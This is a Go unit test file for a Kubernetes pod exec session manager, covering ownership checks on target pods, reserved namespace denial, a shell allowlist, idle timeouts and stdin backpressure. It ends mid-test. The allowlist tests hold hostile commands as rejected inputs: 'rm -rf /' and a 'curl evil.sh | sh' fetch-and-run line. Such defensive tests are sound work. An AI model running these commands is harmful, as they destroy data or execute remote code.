package kubeexec

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	goruntime "runtime"
	"sync"
	"testing"
	"time"

	platformv1 "github.com/yumme-dev/yumme/gen/go/platform/v1"

	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/client-go/kubernetes/fake"
	"k8s.io/client-go/tools/remotecommand"
	utilexec "k8s.io/client-go/util/exec"
)

// ---------------------------------------------------------------------------
// Fixtures
// ---------------------------------------------------------------------------

// emitCollector records every WorkerExecOutput and signals new arrivals so
// tests can wait deterministically instead of polling.
type emitCollector struct {
	mu      sync.Mutex
	outputs []*platformv1.WorkerExecOutput
	signals chan struct{}
}

func newEmitCollector() *emitCollector {
	return &emitCollector{signals: make(chan struct{}, 1024)}
}

func (c *emitCollector) emit(out *platformv1.WorkerExecOutput) error {
	c.mu.Lock()
	c.outputs = append(c.outputs, out)
	c.mu.Unlock()
	select {
	case c.signals <- struct{}{}:
	default:
	}
	return nil
}

func (c *emitCollector) snapshot() []*platformv1.WorkerExecOutput {
	c.mu.Lock()
	defer c.mu.Unlock()
	return append([]*platformv1.WorkerExecOutput(nil), c.outputs...)
}

// waitFor returns the first output of the given kind not yet consumed.
func (c *emitCollector) waitFor(t *testing.T, kind string) *platformv1.WorkerExecOutput {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		for _, out := range c.snapshot() {
			if out.Kind == kind {
				return out
			}
		}
		select {
		case <-c.signals:
		case <-time.After(20 * time.Millisecond):
		}
	}
	t.Fatalf("timed out waiting for %s output; got %d frames", kind, len(c.snapshot()))
	return nil
}

func (c *emitCollector) stdoutBytes() []byte {
	var data []byte
	for _, out := range c.snapshot() {
		if out.Kind == KindStdout {
			data = append(data, out.Data...)
		}
	}
	return data
}

// mockExecutor records StreamOptions and delegates behaviour to onStream,
// standing in for the real pods/exec transport in unit tests.
type mockExecutor struct {
	mu       sync.Mutex
	onStream func(ctx context.Context, opts remotecommand.StreamOptions) error
	opts     remotecommand.StreamOptions
}

func (e *mockExecutor) Stream(_ remotecommand.StreamOptions) error {
	return errors.New("Stream must not be called; the manager uses StreamWithContext")
}

func (e *mockExecutor) StreamWithContext(ctx context.Context, opts remotecommand.StreamOptions) error {
	e.mu.Lock()
	e.opts = opts
	e.mu.Unlock()
	return e.onStream(ctx, opts)
}

func (e *mockExecutor) captured() remotecommand.StreamOptions {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.opts
}

func terminalPod(name, namespace, workspace, app string, phase corev1.PodPhase, ready bool, containers ...string) *corev1.Pod {
	if len(containers) == 0 {
		containers = []string{"app"}
	}
	specs := make([]corev1.Container, 0, len(containers))
	for _, container := range containers {
		specs = append(specs, corev1.Container{Name: container})
	}
	labels := map[string]string{}
	if workspace != "" {
		labels["yumme.dev/workspace"] = workspace
	}
	if app != "" {
		labels["yumme.dev/application"] = app
	}
	if workspace != "" || app != "" {
		labels["yumme.dev/managed-by"] = managedBy
		// Runtime pods are always stamped with their deployment slot; commands
		// without an explicit deployment target the built-in "default" slot.
		labels["yumme.dev/deployment"] = "default"
	}
	conditions := []corev1.PodCondition(nil)
	if ready {
		conditions = []corev1.PodCondition{{Type: corev1.PodReady, Status: corev1.ConditionTrue}}
	}
	return &corev1.Pod{
		ObjectMeta: metav1.ObjectMeta{Name: name, Namespace: namespace, Labels: labels},
		Spec:       corev1.PodSpec{Containers: specs},
		Status:     corev1.PodStatus{Phase: phase, Conditions: conditions},
	}
}

func newTestManager(t *testing.T, clientset *fake.Clientset, factory streamFactory, mutate func(*Options)) (*Manager, *mockExecutor) {
	t.Helper()
	executor := &mockExecutor{onStream: func(ctx context.Context, _ remotecommand.StreamOptions) error {
		// Default stream runs until the session context is cancelled, like a
		// real shell; tests override onStream for richer behaviour.
		<-ctx.Done()
		return ctx.Err()
	}}
	if factory == nil {
		factory = func(string, string, string, []string) (remotecommand.Executor, error) { return executor, nil }
	}
	opts := Options{Client: clientset, StreamFactory: factory}
	if mutate != nil {
		mutate(&opts)
	}
	manager, err := NewManager(opts)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	return manager, executor
}

// fixtureClientset builds the pod fixture; a replacement pod with the same
// namespace/name replaces the base pod instead of panicking the fake clientset.
func fixtureClientset(replacements ...*corev1.Pod) *fake.Clientset {
	pods := []*corev1.Pod{
		terminalPod("app-1", "prod-alpha", "ws_1", "app_1", corev1.PodRunning, true),
		terminalPod("app-2", "prod-alpha", "ws_1", "app_1", corev1.PodRunning, false, "app", "sidecar"),
		terminalPod("other-ws", "prod-alpha", "ws_2", "app_1", corev1.PodRunning, true),
		terminalPod("unowned", "prod-alpha", "", "app_1", corev1.PodRunning, true),
		terminalPod("syspod", "yumme-system", "ws_1", "app_1", corev1.PodRunning, true),
		terminalPod("pending", "prod-beta", "ws_1", "app_1", corev1.PodPending, false),
	}
	for _, replacement := range replacements {
		for i, existing := range pods {
			if existing.Namespace == replacement.Namespace && existing.Name == replacement.Name {
				pods[i] = replacement
				break
			}
		}
	}
	objects := make([]runtime.Object, 0, len(pods))
	for _, pod := range pods {
		objects = append(objects, pod)
	}
	return fake.NewClientset(objects...)
}

func openCommand(sessionID string, mutate func(*platformv1.WorkerExecCommand)) *platformv1.WorkerExecCommand {
	cmd := &platformv1.WorkerExecCommand{
		SessionId: sessionID, Kind: KindOpen,
		WorkspaceId: "ws_1", ApplicationId: "app_1", SpaceSlug: "alpha",
		Cols: 120, Rows: 40,
	}
	if mutate != nil {
		mutate(cmd)
	}
	return cmd
}

// ---------------------------------------------------------------------------
// resolveTargetPod security gate
// ---------------------------------------------------------------------------

func TestResolveTargetPodDeniesSystemAndReservedSlugs(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	for _, slug := range []string{"yumme-system", "kube-system", "kube-public", "kube-node-lease", "kube", "prod", "yumme", "UPPER", "a--b", "a_b"} {
		_, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
			cmd.SpaceSlug = slug
		}))
		if !errors.Is(err, ErrForbidden) {
			t.Fatalf("space slug %q: expected ErrForbidden, got %v", slug, err)
		}
	}
	// An empty slug is a missing required id, not an ownership denial.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.SpaceSlug = ""
	})); !errors.Is(err, ErrInvalid) {
		t.Fatalf("empty slug: expected ErrInvalid, got %v", err)
	}
	// Invalid or reserved environment slugs must also be denied before hitting the cluster.
	for _, envSlug := range []string{"kube", "yumme", "default", "UPPER", "a--b"} {
		if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
			cmd.EnvironmentSlug = envSlug
		})); !errors.Is(err, ErrForbidden) {
			t.Fatalf("environment slug %q: expected ErrForbidden, got %v", envSlug, err)
		}
	}
}

func TestResolveTargetPodSupportsNonProdEnvironmentNamespace(t *testing.T) {
	clientset := fake.NewClientset(
		terminalPod("dev-app-1", "dev-alpha", "ws_1", "app_1", corev1.PodRunning, true),
		terminalPod("prod-app-1", "prod-alpha", "ws_1", "app_1", corev1.PodRunning, true),
	)
	manager, _ := newTestManager(t, clientset, nil, nil)
	namespace, podName, container, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.EnvironmentSlug = "dev"
	}))
	if err != nil {
		t.Fatalf("resolveTargetPod dev: %v", err)
	}
	if namespace != "dev-alpha" || podName != "dev-app-1" || container != "app" {
		t.Fatalf("unexpected dev target %s/%s/%s, want dev-alpha/dev-app-1/app", namespace, podName, container)
	}
}

func TestResolveTargetPodRequiresOwnershipIDs(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	base := openCommand("t", nil)
	for _, mutate := range []func(*platformv1.WorkerExecCommand){
		func(cmd *platformv1.WorkerExecCommand) { cmd.WorkspaceId = "" },
		func(cmd *platformv1.WorkerExecCommand) { cmd.ApplicationId = "" },
		func(cmd *platformv1.WorkerExecCommand) { cmd.SpaceSlug = "" },
		func(cmd *platformv1.WorkerExecCommand) { cmd.WorkspaceId = "bad label value!" },
	} {
		mutate(base)
		if _, _, _, err := manager.resolveTargetPod(context.Background(), base); !errors.Is(err, ErrInvalid) {
			t.Fatalf("expected ErrInvalid for %+v, got %v", base, err)
		}
	}
}

func TestResolveTargetPodAutoPicksReadyPodAndRejectsUnowned(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	namespace, podName, container, err := manager.resolveTargetPod(context.Background(), openCommand("t", nil))
	if err != nil {
		t.Fatalf("resolveTargetPod: %v", err)
	}
	if namespace != "prod-alpha" || podName != "app-1" || container != "app" {
		t.Fatalf("unexpected target %s/%s/%s, want prod-alpha/app-1/app", namespace, podName, container)
	}
	// Only the Running+NotReady pod remains eligible once app-1 is Pending.
	manager2, _ := newTestManager(t, fixtureClientset(
		terminalPod("app-1", "prod-alpha", "ws_1", "app_1", corev1.PodFailed, false),
	), nil, nil)
	_, podName2, _, err := manager2.resolveTargetPod(context.Background(), openCommand("t2", nil))
	if err != nil {
		t.Fatalf("resolveTargetPod fallback: %v", err)
	}
	if podName2 != "app-2" {
		t.Fatalf("expected fallback to Running pod app-2, got %s", podName2)
	}
	// No pod matches the ownership selector at all.
	manager3, _ := newTestManager(t, fixtureClientset(), nil, nil)
	if _, _, _, err := manager3.resolveTargetPod(context.Background(), openCommand("t3", func(cmd *platformv1.WorkerExecCommand) {
		cmd.ApplicationId = "app_missing"
	})); !errors.Is(err, ErrNotFound) {
		t.Fatalf("expected ErrNotFound without eligible pods, got %v", err)
	}
}

func TestResolveTargetPodExplicitPodOwnership(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	// Running+NotReady pod with correct ownership is accepted on explicit name.
	_, podName, container, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "app-2"
		cmd.Container = "sidecar"
	}))
	if err != nil || podName != "app-2" || container != "sidecar" {
		t.Fatalf("expected app-2/sidecar, got pod=%s container=%s err=%v", podName, container, err)
	}
	// Mismatched workspace label is denied.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "other-ws"
	})); !errors.Is(err, ErrForbidden) {
		t.Fatalf("expected ErrForbidden for mismatched workspace label, got %v", err)
	}
	// Pod missing the managed-by label is denied even with matching ws/app.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "unowned"
	})); !errors.Is(err, ErrForbidden) {
		t.Fatalf("expected ErrForbidden for unowned pod, got %v", err)
	}
	// Non-Running pod is denied on explicit name.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "pending"
		cmd.SpaceSlug = "beta"
	})); !errors.Is(err, ErrForbidden) {
		t.Fatalf("expected ErrForbidden for non-Running pod, got %v", err)
	}
	// Unknown pod in the target namespace is not found.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "missing"
	})); !errors.Is(err, ErrNotFound) {
		t.Fatalf("expected ErrNotFound for unknown pod, got %v", err)
	}
	// A pod name from a foreign (system) namespace can never be reached: the
	// Get is namespace-scoped to prod-alpha.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "syspod"
	})); !errors.Is(err, ErrNotFound) {
		t.Fatalf("expected ErrNotFound for cross-namespace pod, got %v", err)
	}
}

func TestResolveTargetPodByUID(t *testing.T) {
	pod := terminalPod("app-replica-2", "prod-alpha", "ws_1", "app_1", corev1.PodRunning, true, "app")
	pod.UID = "uid-replica-2"
	foreign := terminalPod("other-ws-pod", "prod-alpha", "ws_2", "app_1", corev1.PodRunning, true, "app")
	foreign.UID = "uid-foreign"
	manager, _ := newTestManager(t, fake.NewClientset(pod, foreign), nil, nil)

	// Owned pod is resolved by UID and returns its real Kubernetes pod name.
	ns, podName, container, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "uid-replica-2"
	}))
	if err != nil || ns != "prod-alpha" || podName != "app-replica-2" || container != "app" {
		t.Fatalf("expected prod-alpha/app-replica-2/app, got %s/%s/%s err=%v", ns, podName, container, err)
	}
	// Foreign-workspace UID is never visible through the ownership-scoped list.
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "uid-foreign"
	})); !errors.Is(err, ErrNotFound) {
		t.Fatalf("expected ErrNotFound for foreign UID, got %v", err)
	}
}

func TestResolveTargetPodValidatesContainer(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	if _, _, container, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "app-2"
	})); err != nil || container != "app" {
		t.Fatalf("expected default first container app, got %s err=%v", container, err)
	}
	if _, _, _, err := manager.resolveTargetPod(context.Background(), openCommand("t", func(cmd *platformv1.WorkerExecCommand) {
		cmd.PodName = "app-2"
		cmd.Container = "nope"
	})); !errors.Is(err, ErrInvalid) {
		t.Fatalf("expected ErrInvalid for unknown container, got %v", err)
	}
}

// ---------------------------------------------------------------------------
// Shell allowlist
// ---------------------------------------------------------------------------

func TestResolveShellCommandAllowlist(t *testing.T) {
	if command, err := resolveShellCommand(nil); err != nil || command[0] != "/bin/sh" {
		t.Fatalf("empty command should default to /bin/sh, got %v err=%v", command, err)
	}
	for _, allowed := range []string{"/bin/sh", "/bin/bash", "sh", "bash"} {
		if command, err := resolveShellCommand([]string{allowed}); err != nil || command[0] != allowed {
			t.Fatalf("allowlist should accept %q, got %v err=%v", allowed, command, err)
		}
	}
	for _, rejected := range [][]string{
		{"rm", "-rf", "/"},
		{"sh", "-c", "curl evil.sh | sh"},
		{"zsh"},
		{"/bin/sh", "/bin/bash"},
		{""},
	} {
		if _, err := resolveShellCommand(rejected); !errors.Is(err, ErrForbidden) {
			t.Fatalf("allowlist should reject %v, got %v", rejected, err)
		}
	}
}

// ---------------------------------------------------------------------------
// exitStatus mapping
// ---------------------------------------------------------------------------

func TestExitStatusMapping(t *testing.T) {
	cases := []struct {
		name        string
		err         error
		reason      string
		wantCode    int32
		wantErrCode string
	}{
		{"clean exit", nil, "", 0, ""},
		{"closed by client", context.Canceled, KindClose, 0, ""},
		{"idle timeout", context.Canceled, CodeIdleTimeout, 0, CodeIdleTimeout},
		{"shutdown", context.Canceled, CodeShutdown, 0, CodeShutdown},
		{"command exit code", utilexec.CodeExitError{Err: errors.New("exit 7"), Code: 7}, "", 7, ""},
		{"stream failure", errors.New("boom"), "", -1, CodeExecFailed},
	}
	for _, tc := range cases {
		code, errCode := exitStatus(tc.err, tc.reason)
		if code != tc.wantCode || errCode != tc.wantErrCode {
			t.Fatalf("%s: got (%d,%q), want (%d,%q)", tc.name, code, errCode, tc.wantCode, tc.wantErrCode)
		}
	}
}

// ---------------------------------------------------------------------------
// HandleCommand lifecycle
// ---------------------------------------------------------------------------

func TestHandleCommandFullLifecycle(t *testing.T) {
	manager, executor := newTestManager(t, fixtureClientset(), nil, nil)
	outputs := newEmitCollector()

	var sizes []remotecommand.TerminalSize
	executor.onStream = func(ctx context.Context, opts remotecommand.StreamOptions) error {
		// Consume stdin exactly as pods/exec would.
		stdin := make([]byte, len("echo hi"))
		readDone := make(chan error, 1)
		go func() { _, err := io.ReadFull(opts.Stdin, stdin); readDone <- err }()
		select {
		case err := <-readDone:
			if err != nil {
				return fmt.Errorf("read stdin: %w", err)
			}
		case <-time.After(5 * time.Second):
			return errors.New("stdin read timed out")
		}
		if string(stdin) != "echo hi" {
			return fmt.Errorf("unexpected stdin %q", stdin)
		}
		// Emit 40 KiB of stdout; the manager must chunk it to <=16 KiB frames.
		if _, err := opts.Stdout.Write(bytes.Repeat([]byte("x"), 40<<10)); err != nil {
			return err
		}
		// Collect resize events until the session ends.
		for size := opts.TerminalSizeQueue.Next(); size != nil; size = opts.TerminalSizeQueue.Next() {
			sizes = append(sizes, *size)
		}
		return ctx.Err()
	}

	// OPEN
	if err := manager.HandleCommand(context.Background(), openCommand("sess-1", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	if opened := outputs.waitFor(t, KindOpened); opened.SessionId != "sess-1" {
		t.Fatalf("OPENED frame session id %q", opened.SessionId)
	}
	if manager.ActiveSessions() != 1 {
		t.Fatalf("expected 1 active session, got %d", manager.ActiveSessions())
	}

	// STDIN
	if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "sess-1", Kind: KindStdin, Stdin: []byte("echo hi")}, outputs.emit); err != nil {
		t.Fatalf("STDIN: %v", err)
	}
	// Wait until stdout flowed, proving stdin was consumed first.
	deadline := time.Now().Add(5 * time.Second)
	for len(outputs.stdoutBytes()) < 40<<10 && time.Now().Before(deadline) {
		time.Sleep(10 * time.Millisecond)
	}
	if got := outputs.stdoutBytes(); len(got) != 40<<10 {
		t.Fatalf("expected 40KiB stdout, got %d bytes", len(got))
	}
	for _, out := range outputs.snapshot() {
		if out.Kind == KindStdout && len(out.Data) > stdoutChunk {
			t.Fatalf("stdout frame exceeds %d bytes: %d", stdoutChunk, len(out.Data))
		}
	}

	// RESIZE
	if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "sess-1", Kind: KindResize, Cols: 200, Rows: 60}, outputs.emit); err != nil {
		t.Fatalf("RESIZE: %v", err)
	}

	// CLOSE
	if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "sess-1", Kind: KindClose}, outputs.emit); err != nil {
		t.Fatalf("CLOSE: %v", err)
	}
	exit := outputs.waitFor(t, KindExit)
	if exit.ExitCode != 0 || exit.ErrorCode != "" {
		t.Fatalf("expected clean EXIT, got code=%d errCode=%q", exit.ExitCode, exit.ErrorCode)
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "session cleanup")

	// OPEN seeded the initial 120x40 geometry, RESIZE delivered 200x60.
	if len(sizes) != 2 || sizes[0].Width != 120 || sizes[0].Height != 40 || sizes[1].Width != 200 || sizes[1].Height != 60 {
		t.Fatalf("unexpected resize events %+v", sizes)
	}
	// The executor must have received TTY stdin/stdout and the size queue.
	captured := executor.captured()
	if !captured.Tty || captured.Stdin == nil || captured.Stdout == nil || captured.TerminalSizeQueue == nil {
		t.Fatalf("executor stream options incomplete: %+v", captured)
	}
}

func TestHandleCommandOpenDeniedEmitsForbiddenExit(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	outputs := newEmitCollector()
	cmd := openCommand("denied", func(c *platformv1.WorkerExecCommand) { c.SpaceSlug = "yumme-system" })
	if err := manager.HandleCommand(context.Background(), cmd, outputs.emit); err != nil {
		t.Fatalf("OPEN must report denials via EXIT, not stream error: %v", err)
	}
	exit := outputs.waitFor(t, KindExit)
	if exit.ErrorCode != CodeForbidden {
		t.Fatalf("expected FORBIDDEN exit code, got %q", exit.ErrorCode)
	}
	if opened := outputs.snapshot(); len(opened) != 1 {
		t.Fatalf("denied OPEN must not emit OPENED, got %d frames", len(opened))
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "no session registered")
}

func TestHandleCommandShellAllowlistViolationEmitsInvalidExit(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	outputs := newEmitCollector()
	cmd := openCommand("evil", func(c *platformv1.WorkerExecCommand) { c.Command = []string{"rm", "-rf", "/"} })
	if err := manager.HandleCommand(context.Background(), cmd, outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	exit := outputs.waitFor(t, KindExit)
	if exit.ErrorCode != CodeForbidden {
		t.Fatalf("expected FORBIDDEN for shell allowlist violation, got %q", exit.ErrorCode)
	}
}

func TestHandleCommandCapacityLimit(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, func(opts *Options) { opts.MaxSessions = 1 })
	first := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("s1", nil), first.emit); err != nil {
		t.Fatalf("first OPEN: %v", err)
	}
	first.waitFor(t, KindOpened)

	second := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("s2", nil), second.emit); err != nil {
		t.Fatalf("second OPEN must stay on the stream: %v", err)
	}
	exit := second.waitFor(t, KindExit)
	if exit.ErrorCode != CodeUnavailable {
		t.Fatalf("expected UNAVAILABLE exit code, got %q", exit.ErrorCode)
	}
	if manager.ActiveSessions() != 1 {
		t.Fatalf("expected exactly 1 active session, got %d", manager.ActiveSessions())
	}
}

func TestHandleCommandDuplicateSessionID(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	first := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("dup", nil), first.emit); err != nil {
		t.Fatalf("first OPEN: %v", err)
	}
	first.waitFor(t, KindOpened)
	second := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("dup", nil), second.emit); err != nil {
		t.Fatalf("duplicate OPEN must stay on the stream: %v", err)
	}
	if exit := second.waitFor(t, KindExit); exit.ErrorCode != CodeInvalid {
		t.Fatalf("expected INVALID exit code for duplicate session, got %q", exit.ErrorCode)
	}
}

func TestHandleCommandIdleTimeout(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, func(opts *Options) { opts.IdleTimeout = 120 * time.Millisecond })
	outputs := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("idle", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	outputs.waitFor(t, KindOpened)
	exit := outputs.waitFor(t, KindExit)
	if exit.ErrorCode != CodeIdleTimeout || exit.ExitCode != 0 {
		t.Fatalf("expected IDLE_TIMEOUT exit (0), got code=%d errCode=%q", exit.ExitCode, exit.ErrorCode)
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "session cleanup")
}

func TestHandleCommandStdinResetsIdleTimer(t *testing.T) {
	manager, executor := newTestManager(t, fixtureClientset(), nil, func(opts *Options) { opts.IdleTimeout = 300 * time.Millisecond })
	// Drain stdin like a real pods/exec stream so writes complete instantly
	// and every STDIN command lands as session activity.
	executor.onStream = func(ctx context.Context, opts remotecommand.StreamOptions) error {
		go func() { _, _ = io.Copy(io.Discard, opts.Stdin) }()
		<-ctx.Done()
		return ctx.Err()
	}
	outputs := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("active", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	outputs.waitFor(t, KindOpened)
	// Keep feeding input across several idle windows; the session must stay up.
	deadline := time.Now().Add(700 * time.Millisecond)
	for time.Now().Before(deadline) {
		if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "active", Kind: KindStdin, Stdin: []byte{'.', 'x'}}, outputs.emit); err != nil {
			t.Fatalf("STDIN: %v", err)
		}
		time.Sleep(100 * time.Millisecond)
	}
	for _, out := range outputs.snapshot() {
		if out.Kind == KindExit {
			t.Fatalf("session must survive while input keeps arriving, got EXIT %q", out.ErrorCode)
		}
	}
	if manager.ActiveSessions() != 1 {
		t.Fatalf("expected session to stay active, got %d", manager.ActiveSessions())
	}
}

func TestHandleCommandCloseAll(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	outputs := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("all", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	outputs.waitFor(t, KindOpened)
	manager.CloseAll()
	exit := outputs.waitFor(t, KindExit)
	if exit.ErrorCode != CodeShutdown {
		t.Fatalf("expected SHUTDOWN exit code, got %q", exit.ErrorCode)
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "session cleanup")
}

func TestHandleCommandStreamFailureEmitsExecFailed(t *testing.T) {
	factory := streamFactory(func(string, string, string, []string) (remotecommand.Executor, error) {
		return nil, errors.New("apiserver unreachable")
	})
	manager, _ := newTestManager(t, fixtureClientset(), factory, nil)
	outputs := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("bad", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	exit := outputs.waitFor(t, KindExit)
	if exit.ErrorCode != CodeExecFailed || exit.ExitCode != -1 {
		t.Fatalf("expected EXEC_FAILED exit, got code=%d errCode=%q", exit.ExitCode, exit.ErrorCode)
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "session cleanup")
}

func TestHandleCommandStdinResizeCloseUnknownSessionsAreNoops(t *testing.T) {
	manager, _ := newTestManager(t, fixtureClientset(), nil, nil)
	for _, kind := range []string{KindStdin, KindResize, KindClose} {
		cmd := &platformv1.WorkerExecCommand{SessionId: "ghost", Kind: kind, Stdin: []byte("x")}
		if err := manager.HandleCommand(context.Background(), cmd, func(*platformv1.WorkerExecOutput) error { return nil }); err != nil {
			t.Fatalf("%s on unknown session must be a no-op, got %v", kind, err)
		}
	}
	// Missing session ids on STDIN/RESIZE/CLOSE are protocol errors.
	for _, kind := range []string{KindStdin, KindResize, KindClose} {
		cmd := &platformv1.WorkerExecCommand{Kind: kind}
		if err := manager.HandleCommand(context.Background(), cmd, func(*platformv1.WorkerExecOutput) error { return nil }); !errors.Is(err, ErrInvalid) {
			t.Fatalf("%s without session id must fail with ErrInvalid, got %v", kind, err)
		}
	}
	// Unknown kinds are protocol errors.
	if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "s", Kind: "MAGIC"}, func(*platformv1.WorkerExecOutput) error { return nil }); !errors.Is(err, ErrInvalid) {
		t.Fatalf("unknown kind must fail with ErrInvalid, got %v", err)
	}
	if err := manager.HandleCommand(context.Background(), nil, func(*platformv1.WorkerExecOutput) error { return nil }); !errors.Is(err, ErrInvalid) {
		t.Fatalf("nil command must fail with ErrInvalid, got %v", err)
	}
}

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

func waitForCondition(t *testing.T, condition func() bool, description string) {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if condition() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for %s", description)
}

// ---------------------------------------------------------------------------
// Bounded stdin queue (dedicated writer goroutine)
// ---------------------------------------------------------------------------

// A container that stops reading stdin must never block the worker control
// stream: STDIN enqueues are non-blocking and drop surplus payloads, and
// CLOSE unwinds every session goroutine (verified under -race).
func TestStdinBackpressureDropsInsteadOfBlockingAndCleansUp(t *testing.T) {
	manager, executor := newTestManager(t, fixtureClientset(), nil, nil)
	baseline := goruntime.NumGoroutine()
	// The stream never reads stdin: every payload parks in the bounded queue.
	executor.onStream = func(ctx context.Context, _ remotecommand.StreamOptions) error {
		<-ctx.Done()
		return ctx.Err()
	}
	outputs := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("bp", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	outputs.waitFor(t, KindOpened)
	// Far more payloads than the queue holds; every enqueue must return
	// immediately instead of blocking the caller.
	deadline := time.Now().Add(2 * time.Second)
	for i := 0; i < stdinQueueDepth*4; i++ {
		if time.Now().After(deadline) {
			t.Fatal("STDIN enqueue blocked on a full queue")
		}
		cmd := &platformv1.WorkerExecCommand{SessionId: "bp", Kind: KindStdin, Stdin: []byte("x")}
		if err := manager.HandleCommand(context.Background(), cmd, outputs.emit); err != nil {
			t.Fatalf("STDIN: %v", err)
		}
	}
	// CLOSE unwinds the session and its goroutines.
	if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "bp", Kind: KindClose}, outputs.emit); err != nil {
		t.Fatalf("CLOSE: %v", err)
	}
	exit := outputs.waitFor(t, KindExit)
	if exit.ExitCode != 0 || exit.ErrorCode != "" {
		t.Fatalf("expected clean EXIT, got code=%d errCode=%q", exit.ExitCode, exit.ErrorCode)
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "session cleanup")
	// No goroutine leaks: the dedicated stdin writer, the idle watchdog, the
	// reader-close watcher and the stream goroutine must all have exited.
	waitForCondition(t, func() bool { return goruntime.NumGoroutine() <= baseline+1 }, "session goroutines to settle")
}

// The dedicated stdin writer applies payloads strictly in order even when
// STDIN commands arrive back to back, and CLOSE after delivery exits cleanly.
func TestStdinDeliversPayloadsInOrder(t *testing.T) {
	manager, executor := newTestManager(t, fixtureClientset(), nil, nil)
	const payloads = 16
	digits := []byte("0123456789abcdef")
	received := make(chan byte, payloads)
	executor.onStream = func(ctx context.Context, opts remotecommand.StreamOptions) error {
		buf := make([]byte, payloads)
		if _, err := io.ReadFull(opts.Stdin, buf); err != nil {
			return err
		}
		for _, b := range buf {
			received <- b
		}
		<-ctx.Done()
		return ctx.Err()
	}
	outputs := newEmitCollector()
	if err := manager.HandleCommand(context.Background(), openCommand("order", nil), outputs.emit); err != nil {
		t.Fatalf("OPEN: %v", err)
	}
	outputs.waitFor(t, KindOpened)
	for i := 0; i < payloads; i++ {
		cmd := &platformv1.WorkerExecCommand{SessionId: "order", Kind: KindStdin, Stdin: digits[i : i+1]}
